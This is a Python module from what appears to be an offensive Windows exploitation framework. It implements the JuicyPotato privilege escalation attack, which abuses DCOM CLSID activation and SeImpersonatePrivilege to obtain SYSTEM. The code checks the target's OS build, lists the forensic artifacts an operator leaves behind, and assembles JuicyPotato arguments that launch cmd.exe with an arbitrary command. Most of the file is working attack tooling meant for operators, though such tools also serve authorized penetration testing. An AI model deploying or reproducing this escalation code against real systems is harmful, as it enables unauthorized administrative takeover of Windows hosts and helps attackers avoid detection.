"""
winxploit.modules.escalation.potato.juicy_potato - JuicyPotato
================================================================

Implements the JuicyPotato privilege escalation technique which abuses
DCOM CLSID activation to trigger NTLM authentication for token
impersonation.

**Mechanism**: JuicyPotato extends RottenPotato by allowing the operator
to select specific DCOM CLSIDs that trigger the SYSTEM-level NTLM
authentication.  This provides broader compatibility across different
Windows versions and service configurations.

The technique was extremely reliable until Microsoft hardened DCOM
activation on Windows 10 1809+ and Server 2019, which resolved the local
OXID redirect.

Affected OS: Windows 10 <= 1809, Windows Server 2016/2019 (early builds).

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from typing import Any

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.core.module_result import CheckResult
from winxploit.modules.escalation.potato.base import (
    PotatoModuleBase,
)


class JuicyPotato(PotatoModuleBase):
    """JuicyPotato privilege escalation via DCOM CLSID activation abuse.

    This variant allows selecting specific DCOM CLSIDs to trigger NTLM
    authentication.  It was the most reliable Potato technique until
    DCOM hardening on Windows 10 1809+ blocked local OXID resolution.

    A valid CLSID is required; the module provides a default (BITS) but
    operators may need to try alternatives depending on the target.
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/juicy_potato"
    description = (
        "JuicyPotato -- DCOM CLSID activation abuse for SYSTEM "
        "escalation (Windows 10 <= 1809, Server 2016/2019)"
    )
    authors = ["@ohpe", "@decoder_it", "Hackchive Labs"]
    references = [
        "https://ohpe.it/juicy-potato/",
        "https://github.com/ohpe/juicy-potato",
        "https://attack.mitre.org/techniques/T1134/001/",
    ]
    mitre_attack = ["T1134.001"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (JuicyPotato executable)",
        "DCOM activation (COM object instantiation)",
        "Local TCP listener on configurable port",
    ]
    reliability = Reliability.STABLE
    affected_os = [
        "Windows 10 (1607-1809)",
        "Windows Server 2016",
        "Windows Server 2019 (early builds)",
    ]

    variant_name = "juicy_potato"
    variant_binary = "JuicyPotato.exe"

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="PROCESS_NAME",
            description="Process name to spawn (for CreateProcessWithToken)",
            option_type=OptionType.STRING,
            required=False,
            default="cmd.exe",
        )
        self.register_option(
            name="CREATE_PROCESS",
            description="Process creation method: t=CreateProcessWithToken, u=CreateProcessAsUser, *=both",
            option_type=OptionType.ENUM,
            required=False,
            default="t",
            choices=["t", "u", "*"],
        )

    # -- Check -------------------------------------------------------------

    async def check(self, session: Any) -> CheckResult:
        """Check for SeImpersonatePrivilege and verify OS build <= 1809."""
        base_check = await super().check(session)
        if not base_check.vulnerable:
            return base_check

        try:
            stdout, _, _ = await self._exec(
                session, "wmic os get BuildNumber /value"
            )
            if stdout:
                for line in stdout.splitlines():
                    if "BuildNumber=" in line:
                        build = int(line.split("=")[1].strip())
                        if build > 17763:  # > 1809
                            return CheckResult.likely_vulnerable(
                                confidence=0.20,
                                details=(
                                    f"OS build {build} is > 1809; "
                                    f"JuicyPotato is likely blocked by "
                                    f"DCOM hardening.  Consider GodPotato "
                                    f"or RoguePotato."
                                ),
                            )
                        return CheckResult.likely_vulnerable(
                            confidence=0.90,
                            details=(
                                f"OS build {build} is <= 1809; "
                                f"JuicyPotato should work with a valid CLSID."
                            ),
                        )
        except Exception:
            pass

        return base_check

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build JuicyPotato command-line arguments."""
        command = self.get_option("COMMAND")
        clsid = self.get_option("CLSID")
        port = self.get_option("LISTENER_PORT")
        create_process = self.get_option("CREATE_PROCESS")
        process_name = self.get_option("PROCESS_NAME")

        args = [
            f"-t {create_process}",
            f'-p "{process_name}"',
            f'-a "/c {command}"',
            f"-l {port}",
        ]

        if clsid:
            args.append(f"-c {clsid}")

        return " ".join(args)
